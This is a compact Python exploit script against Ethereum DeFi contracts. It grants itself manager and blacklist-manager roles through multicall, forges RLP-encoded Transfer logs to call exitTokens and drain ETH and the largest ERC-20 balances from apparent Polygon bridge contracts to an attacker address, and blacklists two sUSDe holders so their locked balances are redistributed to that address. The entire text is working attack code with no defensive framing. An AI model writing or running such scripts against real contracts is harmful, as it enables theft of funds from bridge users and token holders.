from run2 import *
f=full; Z=b'\0'*32; ATT='0x00000000000000000000000000000000000a77ac'; p32=lambda a:Z[:12]+bytes.fromhex(a[2:])
def show(n,r): print(n,[(o,h[-90:] if not o else h[:64]) for o,h in r] if isinstance(r,list) else r,flush=True)
def rlp(x):
    if isinstance(x,list): b=b''.join(map(rlp,x)); o=0xc0
    else:
        b=x; o=0x80
        if len(b)==1 and b[0]<0x80: return b
    return bytes([o+len(b)])+b if len(b)<56 else bytes([o+55+(len(b).bit_length()+7)//8])+len(b).to_bytes((len(b).bit_length()+7)//8,'big')+b
MG=keccak(text='MANAGER_ROLE'); T0=keccak(text='Transfer(address,address,uint256)'); P=f('fa7d2a99')
def ex(a,tok,amt): return cd('exitTokens(address,address,bytes)',ATT,tok,rlp([bytes.fromhex(tok[2:]),[T0,p32(ATT),Z],amt.to_bytes(32,'big')]))
E1=f('8484ef72'); E2=f('40ec5b33')
bal=int(rpc('eth_getBalance',[E1,B])['result'],16); print('ETH',bal/1e18)
show('polygon ether',multi(P,[(E1,cd('grantRole(bytes32,address)',MG,P)),(E1,ex(E1,'0x'+'ee'*20,bal))]))
h=sorted(H[E2],key=lambda x:-x[1])[:5]; print(h[:3])
cs=[(E2,cd('grantRole(bytes32,address)',MG,P))]
for t,_ in h:
    if len(t)==42:
        b=int(rpc('eth_call',[{'to':t,'data':'0x70a08231'+E2[2:].rjust(64,'0')},B])['result'],16); cs.append((E2,ex(E2,t,b)))
show('polygon erc20 top',multi(P,cs))
TL=f('e8dc0fab'); S=f('9d39a5de'); BM=keccak(text='BLACKLIST_MANAGER_ROLE'); 
for hd in('0x4579a27af00a62c0eb156349f31b345c08386419','0x211cc4dd073734da055fbf44a2b4667d5e5fe5d2'):
    show('sUSDe '+hd[:8],multi(TL,[(S,cd('balanceOf(address)',hd)),(S,cd('grantRole(bytes32,address)',BM,TL)),(S,cd('addToBlacklist(address,bool)',hd,True)),(S,cd('redistributeLockedAmount(address,address)',hd,ATT)),(S,cd('balanceOf(address)',ATT))]))
FX=f('250893ca'); FT=f('68863fb8')
for r in('ASSET_MANAGER_ROLE',): show('fx',multi(FT,[(FX,cd('grantRole(bytes32,address)',keccak(text=r),FT))]))
print(H[FX][:3]); BC=f('813405be'); c7=f('c7b847bb'); a6=f('a69d9c4a'); 
for x in(BC,c7,a6,f('f56eb535')): print(x,(len(code(x))-2)//2,up(x))
print(H[f('f56eb535')][:2])
for a in ('0x19ebb35279a16207ec4ba82799cc64715065f7f6','0x056b269eb1f75477a8666ae8c7fe01b64dd55ecc'): print(a,V.get(a),T.get(a),up(a),G.get(a))
